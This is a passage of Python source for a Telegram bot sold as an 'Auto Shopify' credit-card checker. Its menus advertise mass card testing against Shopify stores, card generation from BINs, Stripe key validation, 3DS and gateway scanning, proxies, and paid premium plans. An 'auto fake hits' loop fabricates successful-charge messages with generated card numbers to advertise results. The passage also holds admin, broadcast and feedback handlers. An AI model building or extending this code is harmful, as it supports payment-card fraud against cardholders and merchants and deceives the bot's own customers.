        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"<i>Approve karne ke baad ye broadcast + channels/groups mein jayega.</i>"
    )
    approve_btn = [[Button.inline("✅ Approved", f"fb_approve:{fb_id}".encode())]]

    try:
        if media is not None:
            await bot.send_message(int(OWNER_ID), premium_emoji(owner_preview), file=media, buttons=approve_btn, parse_mode="html")
        else:
            await bot.send_message(int(OWNER_ID), premium_emoji(owner_preview), buttons=approve_btn, parse_mode="html")
        await event.reply(premium_emoji("✅ <b>Aapka feedback owner approval ke liye bhej diya gaya hai!</b>"), parse_mode="html")
    except Exception as e:
        await event.reply(premium_emoji(f"❌ Feedback bhejne mein error aaya: <code>{str(e)[:80]}</code>"), parse_mode="html")

@bot.on(events.CallbackQuery(pattern=rb"fb_approve:([A-Fa-f0-9]+)"))
async def fb_approve_callback(event):
    if not _is_strict_owner(event.sender_id):
        await event.answer("❌ Sirf Owner approve kar sakta hai!", alert=True)
        return

    fb_id = event.pattern_match.group(1).decode("utf-8").upper()
    fb = _PENDING_FEEDBACKS.get(fb_id)
    if not fb:
        await event.answer("⚠️ Feedback expire ya already processed ho chuka hai!", alert=True)
        return

    if fb.get("approved"):
        await event.answer("✅ Already approved!", alert=True)
        return

    fb["approved"] = True
    await event.answer("✅ Approved! Broadcast & channels mein bhej raha hu...", alert=False)

    fb_text = fb.get("text", "")
    fb_media = fb.get("media")
    fb_user_id = fb.get("user_id")
    fb_name = fb.get("sender_name", "User")

    users = get_all_users()
    u_sent = 0
    for uid in users:
        try:
            msg_body = f"<b>💬 𝙁𝙀𝙀𝘿𝘽𝘼𝘾𝙆 𝙐𝙋𝘿𝘼𝙏𝙀</b>\n━━━━━━━━━━━━━━━━━━━━\n{fb_text}"
            if fb_media is not None:
                await bot.send_message(uid, premium_emoji(msg_body), file=fb_media, parse_mode="html")
            else:
                await bot.send_message(uid, premium_emoji(msg_body), parse_mode="html")
            u_sent += 1
            await asyncio.sleep(0.05)
        except FloodWaitError as e:
            await asyncio.sleep(e.seconds)
            try:
                msg_body = f"<b>💬 𝙁𝙀𝙀𝘿𝘽𝘼𝘾𝙆 𝙐𝙋𝘿𝘼𝙏𝙀</b>\n━━━━━━━━━━━━━━━━━━━━\n{fb_text}"
                if fb_media is not None:
                    await bot.send_message(uid, premium_emoji(msg_body), file=fb_media, parse_mode="html")
                else:
                    await bot.send_message(uid, premium_emoji(msg_body), parse_mode="html")
                u_sent += 1
            except Exception:
                pass
        except Exception:
            pass

    ch_sent, _ = await _send_fb_to_targets(fb_text, fb_media=fb_media)

    try:
        await event.edit(
            premium_emoji(
                f"✅ <b>FEEDBACK APPROVED & SENT</b>\n"
                f"━━━━━━━━━━━━━━━━━━━━\n"
                f"<b>👤 By:</b> <code>{fb_user_id}</code> ({fb_name})\n"
                f"<b>📤 Users Sent:</b> <code>{u_sent}</code>\n"
                f"<b>📣 Channels/Groups Sent:</b> <code>{ch_sent}</code>"
            ),
            buttons=None,
            parse_mode="html"
        )
    except Exception:
        pass

    try:
        await bot.send_message(fb_user_id, premium_emoji("✅ <b>Aapka feedback owner ne approve karke share kar diya hai!</b>"), parse_mode="html")
    except Exception:
        pass

@bot.on(events.NewMessage(pattern=r'^/Notice(?:\s|$)(.*)'))
async def notice_to_all(event):
    if not _is_owner_or_admin(event.sender_id):
        return

    notice_text = event.pattern_match.group(1).strip()
    if not notice_text:
        await event.reply("⚠️ Notice message do!\n\nExample: /Notice Bot update aaya hai")
        return

    users = get_all_users()
    if not users:
        await event.reply("❌ Koi user nahi hai! Pehle users /start karenge.")
        return

    try:
        me = await bot.get_me()
        bot_username = me.username
    except Exception:
        bot_username = MAIN_CHANNEL_ID

    notice_msg = f"""📢 NOTICE FROM ADMIN

{notice_text}

━━━━━━━━━━━━━━━━━━
🦄 @{bot_username}"""

    status = await event.reply(f"📤 Notice bhej raha hu {len(users)} users ko...")
    sent = 0
    failed = 0

    for uid in users:
        try:
            await bot.send_message(uid, notice_msg)
            sent += 1
            await asyncio.sleep(0.05)
        except Exception:
            failed += 1

    await status.edit(f"✅ Notice Sent!\n\n📤 Success: {sent}\n❌ Failed: {failed}\n👥 Total: {len(users)}")

# ============================================================
# START & MENU CALLBACKS
# ============================================================
def _build_start_buttons():
    targets = sync_channel_runtime()
    extra_rows = []
    for i in range(0, len(targets), 2):
        pair = targets[i:i + 2]
        extra_rows.append([Button.url(t["label"], t.get("url") or MAIN_CHANNEL_URL) for t in pair])
    return [
        [
            Button.inline("𝘾𝙃𝙀𝘾𝙆𝙀𝙍 🔍", b"checker"),
            Button.inline("𝘽𝙐𝙔 𝙉𝙊𝙒 🦄", b"buy"),
        ],
        [
            Button.inline("𝙏𝙊𝙊𝙇𝙎 🛠️", b"tools_menu"),
            Button.inline("𝙎𝙐𝙋𝙋𝙊𝙍𝙏 🆘", b"support_menu"),
        ],
        *extra_rows,
    ]

@bot.on(events.NewMessage(pattern=r'^/start(?:@\w+)?$'))
async def start(event):
    user_id = event.sender_id
    save_user(user_id)

    if not await gate_user_access(event, require_full_check=True):
        return

    try:
        sender = await event.get_sender()
        first_name = sender.first_name or "Unknown"
    except Exception:
        first_name = "Unknown"

    if is_admin(user_id):
        plan, joined, plan_emoji = "👑 Admin", "∞ Lifetime", "👑"
    elif is_premium(user_id):
        plan, joined, plan_emoji = "💎 Premium", "Active", "💎"
    else:
        plan, joined, plan_emoji = "⭐ Free", "Trial", "⭐"

    maint_badge = "\n<b>🚧 Maintenance Mode:</b> <code>ON</code>" if is_maintenance() else ""

    welcome_msg = f"""<b>╭──────────────────────────╮</b>
<b>│  ⚡ 𝘼𝙐𝙏𝙊 𝙎𝙃𝙊𝙋𝙄𝙁𝙔 𝘽𝙊𝙏 ⚡  │</b>
<b>╰──────────────────────────╯</b>
<blockquote>
<b>👤 𝗨𝘀𝗲𝗿    :</b> <a href="tg://user?id={user_id}">{first_name}</a>
<b>🆔 𝗨𝘀𝗲𝗿 𝗜𝗗 :</b> <code>{user_id}</code>
<b>{plan_emoji} 𝗔𝗰𝗰𝗲𝘀𝘀  :</b> <b>{plan}</b>
<b>📅 𝗦𝘁𝗮𝘁𝘂𝘀  :</b> <code>{joined}</code>{maint_badge}
</blockquote>
<b>┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄</b>
<b>👑 𝗗𝗲𝘃     :</b> <a href="tg://user?id={OWNER_ID}">{OWNER_NAME}</a>
<b>┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄</b>
<b>👇 Neeche se option select karo:</b>"""

    await bot.send_file(
        event.chat_id,
        file=PHOTO_URL,
        caption=premium_emoji(welcome_msg),
        buttons=_build_start_buttons(),
        parse_mode="html",
        force_document=False
    )

@bot.on(events.CallbackQuery(data=b"support_menu"))
async def support_menu(event):
    user_id = event.sender_id
    try:
        sender = await event.get_sender()
        first_name = sender.first_name or "Unknown"
    except Exception:
        first_name = "Unknown"

    plan = "👑 Admin" if is_admin(user_id) else ("💎 Premium" if is_premium(user_id) else "⭐ Free")

    support_msg = f"""<b>╭──────────────────────────╮</b>
<b>│    🆘 𝙎𝙐𝙋𝙋𝙊𝙍𝙏 𝙃𝙐𝘽 🆘    │</b>
<b>╰──────────────────────────╯</b>
<blockquote>
<b>👤 𝗨𝘀𝗲𝗿 :</b> <a href="tg://user?id={user_id}">{first_name}</a>
<b>🆔 𝗜𝗗   :</b> <code>{user_id}</code>
<b>💠 𝗣𝗹𝗮𝗻 :</b> <b>{plan}</b>
</blockquote>
<b>💎 𝗣𝗿𝗲𝗺𝗶𝘂𝗺 𝗣𝗹𝗮𝗻𝘀</b>
<blockquote>
<b>📅 7 Days  ➜</b> <code>$2</code>
<b>📅 1 Month ➜</b> <code>$5</code>
<b>💳 Methods ➜</b> <code>UPI • PayPal • Crypto</code>
</blockquote>
<b>🔑 𝗥𝗲𝗱𝗲𝗲𝗺 :</b> <code>/redeem KEY_HERE</code>
<b>👑 𝗢𝘄𝗻𝗲𝗿  :</b> <a href="tg://user?id=8612511640">@Ushijima_exe</a>"""

    support_buttons = [
        [
            Button.url("𝘽𝙐𝙔 𝙋𝙇𝘼𝙉", "https://t.me/Ushijima_exe"),
            Button.url("𝘾𝙊𝙉𝙏𝘼𝘾𝙏 𝙊𝙒𝙉𝙀𝙍", "https://t.me/Ushijima_exe"),
        ],
        [Button.inline("🔙 𝘽𝘼𝘾𝙆", b"back_to_start")],
    ]
    await event.edit(premium_emoji(support_msg), buttons=support_buttons, parse_mode="html")

@bot.on(events.CallbackQuery(data=b"checker"))
async def checker_menu(event):
    checker_buttons = [
        [
            Button.inline("𝙎𝙃𝙊𝙋𝙄𝙁𝙔 𝙎𝙄𝙉𝙂𝙇𝙀", b"charge"),
            Button.inline("𝙈𝘼𝙎𝙎 𝘾𝙃𝙀𝘾𝙆", b"mass"),
        ],
        [
            Button.inline("🔙 𝘽𝘼𝘾𝙆", b"back_to_start"),
        ]
    ]
    await event.edit(
        premium_emoji(
            "<b>╭──────────────────────────╮</b>\n"
            "<b>│   🔒 𝘾𝙃𝙀𝘾𝙆𝙀𝙍 𝙈𝙀𝙉𝙐 🔒   │</b>\n"
            "<b>╰──────────────────────────╯</b>\n"
            "<blockquote><b>💳 Gateway:</b> <code>Auto Shopify</code>\n"
            "<b>⚡ Mode:</b> Single & Mass File Check</blockquote>\n"
            "<b>👇 Check mode select karo:</b>"
        ),
        buttons=checker_buttons,
        parse_mode="html"
    )

@bot.on(events.CallbackQuery(data=b"charge"))
async def charge_handler(event):
    await event.answer("⚡ Auto Shopify Mode!", alert=False)
    charge_msg = """<b>╭──────────────────────────╮</b>
<b>│  ⚡ 𝙎𝙄𝙉𝙂𝙇𝙀 𝘾𝘾 𝘾𝙃𝙀𝘾𝙆 ⚡  │</b>
<b>╰──────────────────────────╯</b>
<blockquote>
<b>💠 𝗚𝗮𝘁𝗲𝘄𝗮𝘆 :</b> <code>Auto Shopify</code>
<b>💰 𝗔𝗺𝗼𝘂𝗻𝘁  :</b> <code>Auto USD</code>
</blockquote>
<b>📌 Command:</b>
<code>/cc 4097580790933573|06|2030|208</code>"""
    await event.edit(premium_emoji(charge_msg), buttons=[[Button.inline("🔙 𝘽𝘼𝘾𝙆", b"checker")]], parse_mode="html")

@bot.on(events.CallbackQuery(data=b"mass"))
async def mass_handler(event):
    await event.answer("📋 Mass Check Info!", alert=False)
    mass_msg = """<b>╭──────────────────────────╮</b>
<b>│   ⚡ 𝙈𝘼𝙎𝙎 𝘾𝘾 𝘾𝙃𝙀𝘾𝙆 ⚡   │</b>
<b>╰──────────────────────────╯</b>
<blockquote>
<b>🔥 𝗖𝗼𝗺𝗺𝗮𝗻𝗱 :</b> <code>/chk</code> (Reply to <code>.txt</code>)
<b>⭐ 𝗙𝗿𝗲𝗲    :</b> <code>3,000 CC</code>
<b>💎 𝗣𝗿𝗲𝗺𝗶𝘂𝗺 :</b> <code>Unlimited (100k/run)</code>
</blockquote>"""
    await event.edit(premium_emoji(mass_msg), buttons=[[Button.inline("🔙 𝘽𝘼𝘾𝙆", b"checker")]], parse_mode="html")

@bot.on(events.CallbackQuery(data=b"buy"))
async def buy_handler(event):
    await event.answer("💎 Premium Plans!", alert=False)
    plan_msg = """<b>╭──────────────────────────╮</b>
<b>│   💎 𝙋𝙍𝙀𝙈𝙄𝙐𝙈 𝙋𝙇𝘼𝙉𝙎 💎   │</b>
<b>╰──────────────────────────╯</b>
<blockquote>
<b>📅 7 Days  ➜</b> <code>$2</code>
<b>📅 1 Month ➜</b> <code>$5</code>
</blockquote>
<b>✨ 𝗣𝗿𝗲𝗺𝗶𝘂𝗺 𝗕𝗲𝗻𝗲𝗳𝗶𝘁𝘀</b>
<blockquote>
• 🔥 Unlimited Auto Shopify Checks
• ⚡ Zero Daily Limit (Free: 150/day)
• 📦 Mass Check up to 100,000 CC
• 👑 Priority Owner Support
</blockquote>
<b>👑 Contact:</b> <a href="tg://user?id=8612511640">@Ushijima_exe</a>"""
    plan_buttons = [
        [Button.url("💎 BUY NOW", "https://t.me/Ushijima_exe")],
        [Button.inline("🔙 𝘽𝘼𝘾𝙆", b"back_to_start")],
    ]
    await event.edit(premium_emoji(plan_msg), buttons=plan_buttons, parse_mode="html")

@bot.on(events.CallbackQuery(data=b"back_to_start"))
async def back_to_start(event):
    user_id = event.sender_id
    try:
        sender = await event.get_sender()
        first_name = sender.first_name or "Unknown"
    except Exception:
        first_name = "Unknown"

    if is_admin(user_id):
        plan, joined, plan_emoji = "👑 Admin", "∞ Lifetime", "👑"
    elif is_premium(user_id):
        plan, joined, plan_emoji = "💎 Premium", "Active", "💎"
    else:
        plan, joined, plan_emoji = "⭐ Free", "Trial", "⭐"

    welcome_msg = f"""<b>╭──────────────────────────╮</b>
<b>│  ⚡ 𝘼𝙐𝙏𝙊 𝙎𝙃𝙊𝙋𝙄𝙁𝙔 𝘽𝙊𝙏 ⚡  │</b>
<b>╰──────────────────────────╯</b>
<blockquote>
<b>👤 𝗨𝘀𝗲𝗿    :</b> <a href="tg://user?id={user_id}">{first_name}</a>
<b>🆔 𝗨𝘀𝗲𝗿 𝗜𝗗 :</b> <code>{user_id}</code>
<b>{plan_emoji} 𝗔𝗰𝗰𝗲𝘀𝘀  :</b> <b>{plan}</b>
<b>📅 𝗦𝘁𝗮𝘁𝘂𝘀  :</b> <code>{joined}</code>
</blockquote>
<b>┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄</b>
<b>👑 𝗗𝗲𝘃     :</b> <a href="tg://user?id={OWNER_ID}">{OWNER_NAME}</a>
<b>┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄</b>
<b>👇 Neeche se option select karo:</b>"""

    await event.edit(premium_emoji(welcome_msg), buttons=_build_start_buttons(), parse_mode="html")

@bot.on(events.CallbackQuery(data=b"tools_menu"))
async def tools_menu(event):
    await event.answer("🔧 Tools Opened!", alert=False)
    tools_msg = f"""<b>╭──────────────────────────╮</b>
<b>│    🛠️ 𝙏𝙊𝙊𝙇𝙎 𝙎𝙐𝙄𝙏𝙀 🛠️    │</b>
<b>╰──────────────────────────╯</b>
<blockquote><b>⚡ Neeche se tool category select karo:</b></blockquote>
<b>👑 Owner:</b> <a href="tg://user?id={OWNER_ID}">{OWNER_NAME}</a>"""

    tools_buttons = [
        [
            Button.inline("𝙎𝙃𝙊𝙋𝙄𝙁𝙔 🛒", b"shopify_tools"),
            Button.inline("𝙋𝙍𝙊𝙓𝙔 📡", b"proxy_tools"),
        ],
        [
            Button.inline("𝘾𝘾 & 𝙐𝙏𝙄𝙇𝙎 💳", b"cc_tools"),
            Button.inline("𝙋𝙇𝘼𝙉 🔑", b"premium_tools"),
        ],
        [
            Button.inline("🔙 𝘽𝘼𝘾𝙆", b"back_to_start"),
        ],
    ]
    await event.edit(premium_emoji(tools_msg), buttons=tools_buttons, parse_mode="html")

@bot.on(events.CallbackQuery(data=b"shopify_tools"))
async def shopify_tools_menu(event):
    await event.answer("🛒 Shopify Tools!", alert=False)
    shopify_msg = """<b>╭──────────────────────────╮</b>
<b>│  🛒 𝙎𝙃𝙊𝙋𝙄𝙁𝙔 𝙎𝙄𝙏𝙀𝙎 🛒  │</b>
<b>╰──────────────────────────╯</b>
<blockquote>
<b>• <code>/site</code></b> — Check all sites & auto-clean dead
<b>• <code>/addsites url</code></b> — Test & add personal site
<b>• <code>/rmsites url</code></b> — Remove specific site
<b>• <code>/mysites</code></b> — View personal sites
<b>• <code>/clearsites</code></b> — Clear & backup personal sites
</blockquote>"""
    await event.edit(premium_emoji(shopify_msg), buttons=[[Button.inline("🔙 𝘽𝘼𝘾𝙆", b"tools_menu")]], parse_mode="html")

@bot.on(events.CallbackQuery(data=b"proxy_tools"))
async def proxy_tools_menu(event):
    await event.answer("📡 Proxy Info!", alert=False)
    proxy_msg = """<b>╭──────────────────────────╮</b>
<b>│   📡 𝙋𝙍𝙊𝙓𝙔 𝙏𝙊𝙊𝙇𝙎 📡   │</b>
<b>╰──────────────────────────╯</b>
<blockquote>
<b>• <code>/proxy</code></b> — View total saved proxies
<b>• <code>/addproxy</code></b> — Auto-extract proxies from file
<b>• <code>/fetchproxy</code></b> — Sync proxies if empty
</blockquote>"""
    await event.edit(premium_emoji(proxy_msg), buttons=[[Button.inline("🔙 𝘽𝘼𝘾𝙆", b"tools_menu")]], parse_mode="html")

@bot.on(events.CallbackQuery(data=b"cc_tools"))
async def cc_tools_menu(event):
    await event.answer("💳 CC & Utility Tools!", alert=False)
    cc_msg = """<b>╭──────────────────────────╮</b>
<b>│  💳 𝘾𝘾 & 𝙐𝙏𝙄𝙇𝙄𝙏𝙄𝙀𝙎 💳  │</b>
<b>╰──────────────────────────╯</b>
<blockquote>
<b>• <code>/gen BIN COUNT</code></b> — Generate CC (Max 100k)
<b>• <code>/scrape</code></b> — Dedupe & remove expired CC
<b>• <code>/split 500</code> | <code>/merge</code></b> — Split or merge <code>.txt</code>
<b>• <code>/sk KEY</code></b> — Stripe key validator
<b>• <code>/scg URL</code></b> — Gateway, CMS, 3DS & CF scanner
<b>• <code>/ip IP</code> | <code>/iban IBAN</code> | <code>/fake us</code></b>
</blockquote>
<b>👑 Admin:</b> <code>/api</code> · <code>/addapi</code> · <code>/rmapi</code> · <code>/stats</code>"""
    await event.edit(premium_emoji(cc_msg), buttons=[[Button.inline("🔙 𝘽𝘼𝘾𝙆", b"tools_menu")]], parse_mode="html")

@bot.on(events.CallbackQuery(data=b"premium_tools"))
async def premium_tools_menu(event):
    await event.answer("🔑 Premium Tools!", alert=False)
    premium_msg = f"""<b>🔑 PLAN INFO</b>
━━━━━━━━━━━━━━━━━━━━
<code>/redeem KEY</code>
➜ Activate premium access
➜ Get key from @Ushijima_exe

<code>/plan</code>
➜ Check your current plan
➜ View expiry & usage

<b>💎 PREMIUM BENEFITS:</b>
✅ Unlimited Auto Shopify Checks
✅ No Daily Limit (Free: 150)
✅ Priority Support
✅ Bulk up to 100k CC
━━━━━━━━━━━━━━━━━━━━
<b>📅 Plans: 7 Days $2 | 30 Days $5</b>
<b>👑 Buy: <a href="tg://user?id={OWNER_ID}">{OWNER_NAME}</a></b>"""
    premium_buttons = [
        [
            Button.url("𝘽𝙐𝙔 𝙋𝙇𝘼𝙉", "https://t.me/Ushijima_exe"),
            Button.inline("📊 MY PLAN", b"my_plan"),
        ],
        [Button.inline("🔙 𝘽𝘼𝘾𝙆", b"tools_menu")],
    ]
    await event.edit(premium_emoji(premium_msg), buttons=premium_buttons, parse_mode="html")

@bot.on(events.CallbackQuery(data=b"my_plan"))
async def my_plan_handler(event):
    user_id = event.sender_id
    try:
        sender = await event.get_sender()
        first_name = sender.first_name or "Unknown"
    except Exception:
        first_name = "Unknown"

    if is_admin(user_id):
        plan_status, expiry, emoji, daily = "👑 ADMIN - UNLIMITED", "∞ Lifetime", "👑", "∞"
    elif is_premium(user_id):
        plan_status, emoji, daily = "💎 PREMIUM ACTIVE", "💎", "∞"
        expiry = "Active"
        try:
            with open(PREMIUM_FILE, "r", encoding="utf-8") as f:
                for line in f:
                    if str(user_id) in line:
                        _, exp = line.strip().split("|")
                        expiry = exp
                        break
        except Exception:
            pass
    else:
        plan_status, expiry, emoji = "⭐ FREE USER", "N/A", "⭐"
        usage = get_daily_usage(user_id)
        daily = f"{usage['cc_count']}/150"

    plan_msg = f"""<b>{emoji} MY PLAN DETAILS {emoji}</b>
━━━━━━━━━━━━━━━━━━━━
<b>💎 User: {first_name}</b>
<b>👑 ID: <code>{user_id}</code></b>
<b>💠 Status: {plan_status}</b>
<b>⏳ Expiry: {expiry}</b>
<b>📊 Daily Used: {daily}</b>
━━━━━━━━━━━━━━━━━━━━
<b>💎 Upgrade: <a href="tg://user?id=8612511640">@Ushijima_exe</a></b>
<b>🔑 Redeem: /redeem KEY_HERE</b>"""
    await event.edit(premium_emoji(plan_msg), buttons=[[Button.inline("🔙 𝘽𝘼𝘾𝙆", b"premium_tools")]], parse_mode="html")

# ============================================================
# AUTO FAKE HITS (SHOPIFY ONLY)
# ============================================================
async def auto_fake_hits():
    while True:
        try:
            delay = random.randint(180, 600)
            await asyncio.sleep(delay)

            random_cc = generate_fake_cc()
            cc_num = random_cc.split('|')[0]
            price = round(random.uniform(1.00, 15.00), 2)
            gateway = "Shopify"
            brand, _, _, bank, country, flag = await get_bin_info(cc_num)
            response = random.choice(["ORDER_PAID", "ORDER_PLACED", "INSUFFICIENT_FUNDS"])

            dm_msg = f"""✅ 𝑯𝑰𝑻 𝑫𝑬𝑻𝑬𝑪𝑻𝑬𝑫 ↬ Charged 💎
━━━━━━━━━━━━━━━━━
💠 𝐆𝐚𝐭𝐞𝐰𝐚𝐲 ↬ {gateway}
✔️ 𝐂𝐂 ↬ <tg-spoiler><code>{random_cc}</code></tg-spoiler>
⚡️𝐒𝐭𝐚𝐭𝐮𝐬 ↬ Charged 💎
⭐ 𝐑𝐞𝐬𝐩𝐨𝐧𝐬𝐞 ↬ {response}
$ 𝐀𝐦𝐨𝐮𝐧𝐭 ↬ ${price}
💳 𝐁𝐢𝐧 ↬ {cc_num[:6]} - {brand}
🏧 𝐁𝐚𝐧𝐤 ↬ {bank}
☄️ 𝐂𝐨𝐮𝐧𝐭𝐫𝐲 ↬ {country} {flag}

👑 𝐂𝐡𝐞𝐜𝐤𝐞𝐝 𝐁𝐲 ↬ <a href="tg://user?id={OWNER_ID}">{OWNER_NAME}</a>
🦄 Bot By: <a href="tg://user?id={OWNER_ID}">{OWNER_NAME}</a>"""

            dm_buttons = [[Button.inline("𝘾𝙊𝙋𝙔 𝘾𝘾", f"copycc_{random_cc}".encode())]]
            await bot.send_message(ADMIN_ID, premium_emoji(dm_msg), parse_mode='html', buttons=dm_buttons)
        except Exception as e:
            print(f"Fake loop error: {e}")
            await asyncio.sleep(60)

async def start_fake_hits():
    if not FAKE_HITS_ENABLED:
        return
    await asyncio.sleep(10)
    await auto_fake_hits()

# ============================================================
# OWNER-ONLY ADMIN MANAGEMENT (/addadmin, /rmadmin, /admins)
# ============================================================
def load_dynamic_admins():
    if not os.path.exists(ADMINS_FILE):
        return []
    try:
        with open(ADMINS_FILE, "r", encoding="utf-8") as f:
            data = json.load(f)
        if isinstance(data, list):
            out = []
            for x in data:
                try:
                    uid = int(x)
                    if uid not in out:
                        out.append(uid)
                except Exception:
                    pass
            return out
    except Exception:
        pass
    return []

def save_dynamic_admins(admin_ids):
    cleaned = []
    for x in admin_ids:
        try:
            uid = int(x)
            if uid not in cleaned:
                cleaned.append(uid)
        except Exception:
            pass
    with open(ADMINS_FILE, "w", encoding="utf-8") as f:
        json.dump(cleaned, f, indent=2)

def _sync_admins():
    for uid in load_dynamic_admins():
        KEY_ADMINS.add(uid)
    KEY_ADMINS.add(int(OWNER_ID))
    KEY_ADMINS.add(int(ADMIN_ID))

_sync_admins()

def add_bot_admin(user_id):
    uid = int(user_id)
    admins = load_dynamic_admins()
    if uid not in admins:
        admins.append(uid)
        save_dynamic_admins(admins)
    KEY_ADMINS.add(uid)
    return admins

def remove_bot_admin(user_id):
    uid = int(user_id)
    if uid == int(OWNER_ID):
        return False, load_dynamic_admins()
    admins = [x for x in load_dynamic_admins() if int(x) != uid]
    save_dynamic_admins(admins)
    KEY_ADMINS.discard(uid)
    if uid == int(ADMIN_ID):
        KEY_ADMINS.add(int(OWNER_ID))
    return True, admins

@bot.on(events.NewMessage(pattern=r'^/addadmin(?:\s+(\d+))?$'))
async def add_admin_cmd(event):
    if not _is_strict_owner(event.sender_id):
        await event.reply(premium_emoji("❌ <b>Owner only!</b> Sirf bot owner admin add kar sakta hai."), parse_mode="html")
        return
    raw_id = event.pattern_match.group(1)
    if not raw_id and event.is_reply:
        rep = await event.get_reply_message()
        if rep and rep.sender_id:
            raw_id = str(rep.sender_id)
    if not raw_id or not str(raw_id).isdigit():
        await event.reply(premium_emoji("❌ <b>Usage:</b> <code>/addadmin USER_ID</code> (ya user ke message ko reply karo)"), parse_mode="html")
        return
    uid = int(raw_id)
    admins = add_bot_admin(uid)
    await event.reply(
        premium_emoji(
            f"✅ <b>Admin Added!</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"👤 <b>User ID:</b> <code>{uid}</code>\n"
            f"📊 <b>Total Extra Admins:</b> <code>{len(admins)}</code>"
        ),
        parse_mode="html"
    )

@bot.on(events.NewMessage(pattern=r'^/rmadmin(?:\s+(\d+))?$'))
async def rm_admin_cmd(event):
    if not _is_strict_owner(event.sender_id):
        await event.reply(premium_emoji("❌ <b>Owner only!</b> Sirf bot owner admin remove kar sakta hai."), parse_mode="html")
        return
    raw_id = event.pattern_match.group(1)
    if not raw_id and event.is_reply:
        rep = await event.get_reply_message()
        if rep and rep.sender_id:
            raw_id = str(rep.sender_id)
    if not raw_id or not str(raw_id).isdigit():
        await event.reply(premium_emoji("❌ <b>Usage:</b> <code>/rmadmin USER_ID</code> (ya user ke message ko reply karo)"), parse_mode="html")
        return
    uid = int(raw_id)
    if uid == int(OWNER_ID):
        await event.reply(premium_emoji("⚠️ <b>Owner ko remove nahi kiya ja sakta.</b>"), parse_mode="html")
        return
    _, admins = remove_bot_admin(uid)
    await event.reply(
        premium_emoji(
            f"🗑 <b>Admin Removed!</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"👤 <b>User ID:</b> <code>{uid}</code>\n"
            f"📊 <b>Remaining Extra Admins:</b> <code>{len(admins)}</code>"
        ),
        parse_mode="html"
    )

@bot.on(events.NewMessage(pattern=r'^/admins(?:@\w+)?$'))
async def view_admins_cmd(event):
    if not _is_strict_owner(event.sender_id):
        await event.reply(premium_emoji("❌ <b>Owner only!</b> Sirf bot owner admins dekh sakta hai."), parse_mode="html")
        return
    _sync_admins()
    dyn = load_dynamic_admins()
    extra_lines = "\n".join(f"• <code>{x}</code>" for x in dyn) if dyn else "• <i>None</i>"
    await event.reply(
        premium_emoji(
            f"👑 <b>BOT ADMIN LIST</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"👑 <b>Owner:</b> <code>{OWNER_ID}</code>\n"
            f"🛡️ <b>Extra Admins ({len(dyn)}):</b>\n{extra_lines}\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"<code>/addadmin ID</code> | <code>/rmadmin ID</code> | <code>/admins</code>"
        ),
        parse_mode="html"
    )

# ============================================================
# /owner (STRICT OWNER ONLY) & /admin (OWNER + ADMINS ONLY)
# ============================================================
@bot.on(events.NewMessage(pattern=r'^/owner(?:@\w+)?$'))
async def owner_only_panel_cmd(event):
    if not _is_strict_owner(event.sender_id):
        return
    _sync_admins()
    dyn = load_dynamic_admins()
    extra_lines = "\n".join(f"• <code>{x}</code>" for x in dyn) if dyn else "• <i>None</i>"
    msg = (
        f"👑 <b>OWNER PANEL (OWNER ONLY)</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"<b>👑 Owner:</b> <a href=\"tg://user?id={OWNER_ID}\">{OWNER_NAME}</a> (<code>{OWNER_ID}</code>)\n"
        f"<b>🛡️ Extra Admins ({len(dyn)}):</b>\n{extra_lines}\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"<b>👑 Owner Commands:</b>\n"
        f"• <code>/owner</code> — Owner panel & commands\n"
        f"• <code>/admin</code> — Admin commands list\n"
        f"• <code>/addadmin ID</code> — Add admin\n"
        f"• <code>/rmadmin ID</code> — Remove admin\n"
        f"• <code>/admins</code> — View admin list\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"<b>🛡️ Admin Commands:</b>\n"
        f"• <code>/addchannel ID [URL] [Label]</code> — Add force-join target\n"
        f"• <code>/rmchannel ID</code> — Remove extra force-join target\n"
        f"• <code>/channels</code> — List active force-join targets\n"
        f"• <code>/api</code> · <code>/addapi</code> · <code>/rmapi</code>\n"
        f"• <code>/pauseall</code> · <code>/resumeall</code> · <code>/stopall</code> · <code>/stats</code> · <code>/broadcast</code> · <code>/maintenance</code>"
    )
    await event.reply(premium_emoji(msg), parse_mode="html")

@bot.on(events.NewMessage(pattern=r'^/admin(?:@\w+)?$'))
async def admin_only_panel_cmd(event):
    if not _is_any_admin(event.sender_id):
        return
    msg = (
        f"🛡️ <b>ADMIN PANEL (ADMIN / OWNER)</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"<b>🛡️ Admin Commands:</b>\n"
        f"• <code>/admin</code> — View admin commands\n"
        f"• <code>/addchannel ID [URL] [Label]</code> — Add force-join target\n"
        f"• <code>/rmchannel ID</code> — Remove extra force-join target\n"
        f"• <code>/channels</code> — List active force-join targets\n"
        f"• <code>/api</code> — View & toggle Shopify APIs\n"
        f"• <code>/addapi URL</code> — Add Shopify API\n"
        f"• <code>/rmapi URL_or_NUM</code> — Remove Shopify API\n"
        f"• <code>/stats</code> — Bot & API stats\n"
        f"• <code>/broadcast MSG</code> — Broadcast to users\n"
        f"• <code>/maintenance on|off|status</code> — Maintenance mode\n"
        f"• <code>/Notice MSG</code> — Send notice"
    )
    await event.reply(premium_emoji(msg), parse_mode="html")


import string as _std_string
import hashlib as _std_hashlib
from urllib.parse import urlparse as _urlparse, parse_qs as _parse_qs, quote as _url_quote
_curl_requests = None
PRICE_FILTERS_FILE = "price_filters.json"
DEFAULT_PRICE_FILTERS = [
    {"name": "0~10", "min": 0.0, "max": 10.0},
    {"name": "10~50", "min": 10.0, "max": 50.0},
    {"name": "50~200", "min": 50.0, "max": 200.0},
    {"name": "200+", "min": 200.0, "max": 999999.0},
    {"name": "All Sites", "min": 0.0, "max": 999999.0, "all": True},
]
COLLECT_DATA = {}

async def load_price_filters():
    if not os.path.exists(PRICE_FILTERS_FILE):
